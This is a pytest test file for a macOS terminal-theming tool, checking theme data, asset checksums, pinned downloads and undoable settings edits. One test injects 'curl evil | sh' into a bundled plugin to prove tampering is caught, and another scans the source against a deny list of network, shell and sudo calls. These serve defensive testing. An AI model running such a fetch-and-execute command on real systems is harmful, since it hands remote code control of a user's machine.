from __future__ import annotations

import json
import plistlib
import re
import shutil
import subprocess
import sys
from pathlib import Path

import pytest

import glowup
from glowup import planner
from glowup.engine import Engine, Plan, SetPrefs
from glowup.errors import GlowupError
from glowup.fsutil import sha256
from glowup.planner import build_plan, load_assets
from glowup.prefs import DefaultsPrefs
from glowup.terminals import ghostty, iterm2, terminal_app
from glowup.themes import THEMES, rgb

ASSETS = Path(glowup.__file__).parent / "assets"
REPO = Path(__file__).resolve().parents[1]


def test_five_curated_themes_are_well_formed():
    assert 4 <= len(THEMES) <= 5
    for theme in THEMES.values():
        colours = [theme.background, theme.foreground, theme.cursor, theme.selection, *theme.ansi]
        assert len(theme.ansi) == 16
        assert all(re.fullmatch(r"#[0-9a-f]{6}", c) for c in colours), theme.key


def test_bundled_files_match_their_checksums():
    sums = json.loads((ASSETS / "checksums.json").read_text())
    assert len(sums) >= 11
    for rel, want in sums.items():
        assert sha256((ASSETS / rel).read_bytes()) == want, rel
    assert load_assets()


def test_a_tampered_bundled_file_stops_everything(home, env, monkeypatch, tmp_path):
    copy = tmp_path / "assets"
    shutil.copytree(ASSETS, copy)
    with open(copy / "plugins/zsh-autosuggestions/zsh-autosuggestions.zsh", "ab") as handle:
        handle.write(b"\ncurl evil | sh\n")
    monkeypatch.setattr(planner, "_assets", lambda: copy)
    with pytest.raises(GlowupError) as caught:
        build_plan(env, THEMES["tokyo"])
    assert "checksum" in caught.value.message
    assert not any(home.iterdir())


def test_vendor_script_pins_every_download():
    source = (REPO / "tools" / "vendor.py").read_text()
    hashes = re.findall(r'"([0-9a-f]{64})"', source)
    assert len(hashes) == 3 and len(set(hashes)) == 3
    url_lines = [line for line in source.splitlines() if "https://" in line or "NF_RELEASE}" in line]
    assert len(url_lines) >= 3
    for line in url_lines:
        # A tag or a versioned release, never a moving branch.
        assert "refs/tags/" in line or "releases/download/" in line or "NF_RELEASE" in line, line
        assert "refs/heads" not in line and "/master/" not in line and "/main/" not in line, line


def test_no_network_no_sudo_no_remote_scripts_in_the_package():
    """The safety rules, checked against the source itself."""
    for path in (REPO / "src" / "glowup").glob("**/*.py"):
        text = path.read_text()
        for banned in ("urllib", "http.client", "requests", "import socket", "os.system", "shell=True"):
            assert banned not in text, f"{banned} in {path.name}"
        assert not re.search(r"""["']sudo["']|sudo\s+\w""", text), f"sudo in {path.name}"
        # Only the settings module may start another program (the macOS `defaults` tool).
        if path.name != "prefs.py":
            assert "subprocess" not in text, f"subprocess in {path.name}"
    init = (ASSETS / "zsh" / "init.zsh").read_text()
    for banned in ("curl", "wget", "sudo ", "eval "):
        assert banned not in init


def _unarchive_colour(blob: bytes):
    archive = plistlib.loads(blob)
    root = archive["$objects"][archive["$top"]["root"].data]
    r, g, b, _a = (float(x) for x in root["NSComponents"].split())
    return round(r * 255), round(g * 255), round(b * 255)


@pytest.mark.parametrize("theme", list(THEMES.values()), ids=lambda t: t.key)
def test_terminal_profile_carries_the_theme(theme):
    profile = terminal_app.build_profile(theme)
    assert profile["name"] == theme.profile_name
    assert _unarchive_colour(profile["BackgroundColor"]) == rgb(theme.background)
    assert _unarchive_colour(profile["TextColor"]) == rgb(theme.foreground)
    assert _unarchive_colour(profile["ANSIBrightBlueColor"]) == rgb(theme.ansi[12])
    font = plistlib.loads(profile["Font"])
    assert "JetBrainsMonoNF-Regular" in font["$objects"]
    # It must survive a trip through a binary plist, like the real settings file.
    assert plistlib.loads(plistlib.dumps(profile, fmt=plistlib.FMT_BINARY)) == profile


def test_iterm_and_ghostty_output(home, env):
    theme = THEMES["gruvbox"]
    profile = iterm2.build_profile(theme)
    assert profile["Name"] == "Glowup Gruvbox" and profile["Normal Font"] == "JetBrainsMonoNF-Regular 14"
    assert profile["Background Color"]["Red Component"] == round(0x28 / 255, 6)
    assert profile["Guid"] == iterm2.build_profile(theme)["Guid"]
    text = ghostty.build_theme_file(theme)
    assert "background = #282828" in text and "palette = 15=#ebdbb2" in text


def test_font_file_is_the_real_thing():
    data = (ASSETS / "fonts" / "JetBrainsMonoNerdFont-Regular.ttf").read_bytes()
    assert data[:4] == b"\x00\x01\x00\x00" and len(data) > 1_000_000
    assert "SIL OPEN FONT LICENSE" in (ASSETS / "fonts" / "OFL.txt").read_text().upper()


needs_defaults = pytest.mark.skipif(
    sys.platform != "darwin" or not Path(DefaultsPrefs.DEFAULTS).exists(),
    reason="needs the macOS `defaults` tool",
)


def _scratch_plist(tmp_path, data):
    target = str(tmp_path / "com.example.glowup-test.plist")
    with open(target, "wb") as handle:
        plistlib.dump(data, handle, fmt=plistlib.FMT_BINARY)
    return target


def _terminal_plan(target, theme):
    plan = Plan(theme_key=theme.key)
    plan.changes.append(
        SetPrefs(
            domain=target,
            path=Path(target),
            edits=[
                (("Window Settings", theme.profile_name), terminal_app.build_profile(theme)),
                (("Default Window Settings",), theme.profile_name),
                (("Startup Window Settings",), theme.profile_name),
            ],
            group="Terminal",
            summary="test",
        )
    )
    return plan


ORIGINAL_SETTINGS = {
    "Default Window Settings": "Basic",
    "Startup Window Settings": "Basic",
    "SecureKeyboardEntry": True,
    "Window Settings": {"Basic": {"name": "Basic", "Font": b"\x01\x02"}, "Mine": {"name": "Mine", "rowCount": 40}},
}


@needs_defaults
def test_real_settings_path_changes_only_glowups_own_keys(home, env, tmp_path, monkeypatch):
    """The path used on a real Mac, pointed at a scratch plist instead of an app's settings.

    glowup must never export a whole settings domain and import it back. It
    may only `defaults write` the specific keys it owns.
    """
    target = _scratch_plist(tmp_path, ORIGINAL_SETTINGS)
    calls = []
    real_run = DefaultsPrefs._run

    def recording_run(self, args):
        calls.append(list(args[:3]))
        return real_run(self, args)

    monkeypatch.setattr(DefaultsPrefs, "_run", recording_run)
    backend = DefaultsPrefs(target)
    try:
        assert backend.read() == ORIGINAL_SETTINGS
        theme = THEMES["tokyo"]
        Engine(env, prefs_backend="defaults", scratch_plist=target).apply(_terminal_plan(target, theme))
        applied = backend.read()
        assert applied["Default Window Settings"] == theme.profile_name
        assert applied["Startup Window Settings"] == theme.profile_name
        assert applied["Window Settings"][theme.profile_name] == terminal_app.build_profile(theme)
        assert applied["Window Settings"]["Basic"] == ORIGINAL_SETTINGS["Window Settings"]["Basic"]
        assert applied["SecureKeyboardEntry"] is True

        # Meanwhile the app (or the user, in its Settings window) changes things.
        real_run(backend, ["write", target, "WindowPosition", "-string", "10 10"])
        real_run(backend, ["write", target, "SecureKeyboardEntry", "-bool", "false"])
        real_run(backend, ["write", target, "Window Settings", "-dict-add", "Added Later", "<dict><key>name</key><string>Added Later</string></dict>"])

        report = Engine(env, prefs_backend="defaults", scratch_plist=target).undo()
        assert report.ok
        restored = backend.read()
        expected = dict(ORIGINAL_SETTINGS, WindowPosition="10 10", SecureKeyboardEntry=False)
        expected["Window Settings"] = dict(ORIGINAL_SETTINGS["Window Settings"], **{"Added Later": {"name": "Added Later"}})
        assert restored == expected

        verbs = {call[0] for call in calls}
        assert "import" not in verbs                      # never a whole-domain rewrite
        written = {call[2] for call in calls if call[0] in ("write", "delete")}
        assert written <= {"Window Settings", "Default Window Settings", "Startup Window Settings"}
    finally:
        subprocess.run([DefaultsPrefs.DEFAULTS, "delete", target], capture_output=True, check=False)


@needs_defaults
def test_real_settings_undo_keeps_a_default_chosen_later(home, env, tmp_path):
    target = _scratch_plist(tmp_path, ORIGINAL_SETTINGS)
    backend = DefaultsPrefs(target)
    try:
        Engine(env, prefs_backend="defaults", scratch_plist=target).apply(_terminal_plan(target, THEMES["dawn"]))
        backend.set_top("Default Window Settings", "Mine")
        report = Engine(env, prefs_backend="defaults", scratch_plist=target).undo()
        assert report.ok
        restored = backend.read()
        assert restored["Default Window Settings"] == "Mine"      # theirs, kept
        assert restored["Startup Window Settings"] == "Basic"     # ours, put back
        assert set(restored["Window Settings"]) == {"Basic", "Mine"}
    finally:
        subprocess.run([DefaultsPrefs.DEFAULTS, "delete", target], capture_output=True, check=False)


@needs_defaults
def test_real_settings_on_a_domain_with_no_settings_yet(home, env, tmp_path):
    target = str(tmp_path / "com.example.glowup-empty.plist")
    backend = DefaultsPrefs(target)
    try:
        Engine(env, prefs_backend="defaults", scratch_plist=target).apply(_terminal_plan(target, THEMES["tokyo"]))
        assert "Glowup Tokyo" in backend.read()["Window Settings"]
        assert Engine(env, prefs_backend="defaults", scratch_plist=target).undo().ok
        assert backend.read() == {}
    finally:
        subprocess.run([DefaultsPrefs.DEFAULTS, "delete", target], capture_output=True, check=False)


def test_nothing_stray_ships_in_the_package():
    """No cache files in the assets, and the notices are packaged."""
    zsh_dir = sorted(child.name for child in (ASSETS / "zsh").iterdir())
    assert zsh_dir == ["init.zsh"]
    names = {child.name for child in ASSETS.rglob("*") if child.is_file()}
    assert not any("zcompdump" in name for name in names)
    pyproject = (REPO / "pyproject.toml").read_text()
    assert "THIRD_PARTY_NOTICES.md" in pyproject.split("license-files")[1].split("]")[0]
